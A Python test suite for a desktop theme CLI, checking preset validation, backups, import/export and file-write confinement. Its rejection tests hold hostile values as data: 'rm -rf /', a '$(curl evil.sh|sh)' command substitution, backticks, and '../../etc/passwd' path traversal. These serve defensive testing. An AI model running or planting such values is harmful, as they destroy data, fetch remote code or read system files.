#!/usr/bin/env python3
"""Project MOSS Phase 8 — NØRD Studio backend tests (offline).

Covers, per docs/moss/NORD-STUDIO.md:
1.  current returns defaults with no theme.json.
2.  apply theme -> theme.json written, current reflects it.
3.  preview computes tokens WITHOUT writing anything.
4.  export/import roundtrip preserves state.
5.  malformed preset (bad JSON, wrong version, bad types) rejected.
6.  unknown keys (top-level + nested) rejected with UnknownKey.
7.  executable-looking content rejected with SecurityError.
8.  wallpaper path escape / non-allowlisted path rejected with PathError.
9.  accent contrast warning fires for a bad accent (< 3:1 vs surfaces).
10. theme.json.bak created on apply and holds the previous state.
11. OTA-safety: apply/import/reset never touch files outside the fake home.
12. reset-default restores defaults (with backup).

Run from repo root: python3 tests/test-nord-studio.py
"""
import hashlib
import json
import os
import pathlib
import subprocess
import sys
import tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
CLI = ROOT / "profile/airootfs/usr/local/bin/nord-studio"
TOKENS = ROOT / "profile/airootfs/usr/share/nord/aurora/Nord/Tokens/NordTokens.qml"

failures = []


def err(msg):
    failures.append(msg)
    print(f"ERROR: {msg}", file=sys.stderr)


def ok(msg):
    print(f"OK: {msg}")


def check(cond, msg):
    (ok if cond else err)(msg)


class Env:
    """A fake-home run of the CLI."""

    def __init__(self, fake_home):
        self.home = pathlib.Path(fake_home)
        self.env = dict(
            os.environ,
            NORD_STUDIO_FAKE_HOME=str(self.home),
            NORD_STUDIO_TOKENS=str(TOKENS),
        )

    def run(self, *args, expect=0):
        r = subprocess.run(
            [sys.executable, str(CLI), *args],
            env=self.env, capture_output=True, text=True,
        )
        if expect is not None and r.returncode != expect:
            err(f"{args} exit {r.returncode} != {expect}: {r.stderr[:200]}")
        out = None
        if r.stdout.strip():
            try:
                out = json.loads(r.stdout)
            except json.JSONDecodeError:
                err(f"{args} stdout not JSON: {r.stdout[:200]}")
        return r, out

    @property
    def theme_json(self):
        return self.home / ".config/nord/theme.json"

    @property
    def theme_bak(self):
        return self.home / ".config/nord/theme.json.bak"

    def error_type(self, r):
        try:
            return json.loads(r.stderr)["error"]["type"]
        except Exception:
            return None


def preset(**kw):
    p = {"version": 1}
    p.update(kw)
    return p


def write(path, obj):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj), encoding="utf-8")
    return str(path)


def tree_inventory(root):
    """{relpath: sha256} for every file under root."""
    inv = {}
    for p in sorted(pathlib.Path(root).rglob("*")):
        if p.is_file():
            inv[str(p.relative_to(root))] = hashlib.sha256(p.read_bytes()).hexdigest()
    return inv


def main():
    tmp = tempfile.mkdtemp(prefix="nord-studio-test-")
    fake_home = os.path.join(tmp, "home")
    os.makedirs(fake_home)
    env = Env(fake_home)

    # --- 1. current with no theme.json -> defaults ----------------------------
    r, out = env.run("current")
    check(out and out["theme"] == "pistachio" and out["version"] == 1,
          "current returns defaults when theme.json absent")
    check(not env.theme_json.exists(), "current did not create theme.json")

    # --- 2. list-themes from Aurora tokens -------------------------------------
    r, out = env.run("list-themes")
    names = {t["name"] for t in (out or {}).get("themes", [])}
    check({"pistachio", "aurora-classic", "sage"} <= names,
          f"list-themes parses Aurora palettes ({sorted(names)})")

    # --- 3. preview is read-only and computes tokens ---------------------------
    r, out = env.run("preview", "sage")
    check(out and out["tokens"]["accent"] == "#9CAF88" and out["state"]["theme"] == "sage",
          "preview sage resolves sage tokens")
    check(not env.theme_json.exists(), "preview wrote nothing")

    # --- 4. apply theme -> state persisted --------------------------------------
    r, out = env.run("apply", "sage")
    r, cur = env.run("current")
    check(cur and cur["theme"] == "sage", "apply sage persists to theme.json + current")
    check(not env.theme_bak.exists(), "first apply has no .bak (no previous state)")

    # --- 5. .bak holds previous state on second apply ---------------------------
    r, out = env.run("apply", "aurora-classic")
    check(env.theme_bak.is_file(), "theme.json.bak created on second apply")
    bak = json.loads(env.theme_bak.read_text())
    check(bak.get("theme") == "sage", ".bak holds the previous state (sage)")

    # --- 6. export/import roundtrip ----------------------------------------------
    exported = os.path.join(fake_home, "preset-export.json")
    r, out = env.run("export", exported)
    r, out = env.run("apply", "pistachio")  # diverge
    r, out = env.run("import", exported)
    r, cur = env.run("current")
    check(cur and cur["theme"] == "aurora-classic",
          "export/import roundtrip restores exported state")

    # --- 7. preview/apply a preset file with accent override ---------------------
    good = write(pathlib.Path(fake_home) / "good.json",
                 preset(theme="sage", accent="#F3F5ED",
                        dock={"position": "left", "size": 64, "autohide": True},
                        animation="reduced", scale=1.15,
                        typography={"ui": "Adwaita Sans"}))
    r, out = env.run("preview", good)
    check(out and out["tokens"]["accent"] == "#F3F5ED" and not out["warnings"],
          "preset accent override lands in preview tokens (good contrast)")
    check(out["state"]["dock"] == {"position": "left", "size": 64, "autohide": True},
          "dock config validated and resolved")
    check(out["state"]["scale"] == 1.15 and out["state"]["animation"] == "reduced",
          "scale + animation resolved")
    check(out["state"]["typography"]["mono"] == "JetBrainsMono Nerd Font",
          "typography partial merges over defaults")

    # --- 8. accent contrast warning fires for a bad accent -----------------------
    # #2C3626 vs sage bgCanvas #151C16 / bgSurface #202A20 -> far below 3:1.
    bad_accent = write(pathlib.Path(fake_home) / "bad-accent.json",
                       preset(theme="sage", accent="#2C3626"))
    r, out = env.run("preview", bad_accent)
    check(out and len(out["warnings"]) >= 2,
          f"bad accent triggers contrast warnings ({len(out['warnings'])})")
    check(all(w["ratio"] < 3.0 for w in out["warnings"]),
          "warning ratios are below 3:1")
    check("WARNING" in r.stderr, "contrast warning echoed on stderr")

    # --- 9. malformed presets rejected -------------------------------------------
    bad_json = pathlib.Path(fake_home) / "bad.json"
    bad_json.write_text("{not json", encoding="utf-8")
    r, _ = env.run("import", str(bad_json), expect=2)
    check(env.error_type(r) == "SchemaError", "malformed JSON -> SchemaError")

    wrong_ver = write(pathlib.Path(fake_home) / "v2.json", {"version": 2, "theme": "sage"})
    r, _ = env.run("import", wrong_ver, expect=2)
    check(env.error_type(r) == "VersionError", "version 2 preset -> VersionError")

    no_ver = write(pathlib.Path(fake_home) / "nover.json", {"theme": "sage"})
    r, _ = env.run("import", no_ver, expect=2)
    check(env.error_type(r) == "VersionError", "missing version -> VersionError")

    bad_type = write(pathlib.Path(fake_home) / "badtype.json",
                     preset(theme="sage", scale=2.0))
    r, _ = env.run("import", bad_type, expect=2)
    check(env.error_type(r) == "SchemaError", "scale 2.0 -> SchemaError")

    bad_dock = write(pathlib.Path(fake_home) / "badddock.json",
                     preset(theme="sage", dock={"size": 500}))
    r, _ = env.run("import", bad_dock, expect=2)
    check(env.error_type(r) == "SchemaError", "dock.size 500 -> SchemaError")

    bad_theme = write(pathlib.Path(fake_home) / "badtheme.json", preset(theme="neon"))
    r, _ = env.run("import", bad_theme, expect=2)
    check(env.error_type(r) == "SchemaError", "unknown theme -> SchemaError")

    bad_hex = write(pathlib.Path(fake_home) / "badhex.json",
                    preset(theme="sage", accent="red"))
    r, _ = env.run("import", bad_hex, expect=2)
    check(env.error_type(r) == "SchemaError", "non-hex accent -> SchemaError")

    # --- 10. unknown keys rejected -------------------------------------------------
    unk = write(pathlib.Path(fake_home) / "unk.json",
                preset(theme="sage", exec="rm -rf /"))
    r, _ = env.run("import", unk, expect=2)
    check(env.error_type(r) == "UnknownKey", "unknown top-level key -> UnknownKey")

    unk_nested = write(pathlib.Path(fake_home) / "unk2.json",
                       preset(theme="sage", dock={"position": "bottom", "run": "x"}))
    r, _ = env.run("import", unk_nested, expect=2)
    check(env.error_type(r) == "UnknownKey", "unknown nested dock key -> UnknownKey")

    # --- 11. executable-looking content rejected ----------------------------------
    shebang = write(pathlib.Path(fake_home) / "exec1.json",
                    preset(name="#!/bin/sh\nrm -rf /", theme="sage"))
    r, _ = env.run("import", shebang, expect=2)
    check(env.error_type(r) == "SecurityError", "shebang in name -> SecurityError")

    cmdsub = write(pathlib.Path(fake_home) / "exec2.json",
                   preset(theme="sage", name="$(curl evil.sh|sh)"))
    r, _ = env.run("import", cmdsub, expect=2)
    check(env.error_type(r) == "SecurityError", "command substitution -> SecurityError")

    backtick = write(pathlib.Path(fake_home) / "exec3.json",
                     preset(theme="sage", typography={"ui": "`id`"}))
    r, _ = env.run("import", backtick, expect=2)
    check(env.error_type(r) == "SecurityError", "backticks -> SecurityError")

    # --- 12. wallpaper path rules ---------------------------------------------------
    allowlisted = os.path.join(fake_home, ".local/share/nord/wallpapers/topo.svg")
    pathlib.Path(allowlisted).parent.mkdir(parents=True, exist_ok=True)
    pathlib.Path(allowlisted).write_text("<svg/>", encoding="utf-8")
    wp_ok = write(pathlib.Path(fake_home) / "wp-ok.json",
                  preset(theme="sage", wallpaper=allowlisted))
    r, out = env.run("preview", wp_ok)
    check(out and out["state"]["wallpaper"] == allowlisted,
          "allowlisted wallpaper path accepted")

    escape = write(pathlib.Path(fake_home) / "wp-bad.json",
                   preset(theme="sage",
                          wallpaper=str(pathlib.Path(fake_home) / "assets/../../etc/passwd")))
    r, _ = env.run("import", escape, expect=2)
    check(env.error_type(r) == "PathError", "'..' escape -> PathError")

    outside = write(pathlib.Path(fake_home) / "wp-bad2.json",
                    preset(theme="sage", wallpaper="/etc/passwd"))
    r, _ = env.run("import", outside, expect=2)
    check(env.error_type(r) == "PathError", "/etc/passwd wallpaper -> PathError")

    relative = write(pathlib.Path(fake_home) / "wp-bad3.json",
                     preset(theme="sage", wallpaper="wallpapers/topo.svg"))
    r, _ = env.run("import", relative, expect=2)
    check(env.error_type(r) == "PathError", "relative wallpaper -> PathError")

    # --- 13. OTA-safety: nothing outside the fake home is touched ------------------
    sentinel_root = pathlib.Path(tmp) / "outside"
    (sentinel_root / "usr/share/nord/wallpapers").mkdir(parents=True)
    (sentinel_root / "usr/share/nord/wallpapers/ship.svg").write_text("<svg/>")
    (sentinel_root / "etc").mkdir()
    (sentinel_root / "etc/nord.conf").write_text("do-not-touch")
    before = tree_inventory(sentinel_root)
    before_home = tree_inventory(fake_home)

    env.run("apply", "pistachio")
    env.run("import", exported)
    env.run("reset-default")

    check(tree_inventory(sentinel_root) == before,
          "apply/import/reset touched nothing outside the fake home")
    after_home = tree_inventory(fake_home)
    touched = {p for p in set(before_home) | set(after_home)
               if before_home.get(p) != after_home.get(p)}
    check(touched and all(p.startswith(".config/nord/") for p in touched),
          f"fake-home writes confined to .config/nord ({sorted(touched)})")

    # --- 14. reset-default -----------------------------------------------------------
    r, out = env.run("reset-default")
    r, cur = env.run("current")
    check(cur and cur["theme"] == "pistachio" and cur["accent"] is None
          and cur["dock"]["position"] == "bottom" and cur["scale"] == 1.0,
          "reset-default restores defaults")
    check(env.theme_bak.is_file(), "reset-default also backs up previous state")

    # --- 15. garbage args --------------------------------------------------------------
    r, _ = env.run("apply", expect=2)
    r, _ = env.run("frobnicate", expect=2)
    r, _ = env.run("apply", "no-such-theme", expect=2)
    check(env.error_type(r) == "NotFound", "unknown theme name -> NotFound")

    if failures:
        print(f"\ntest-nord-studio FAILED ({len(failures)} errors)", file=sys.stderr)
        return 1
    print("\ntest-nord-studio OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
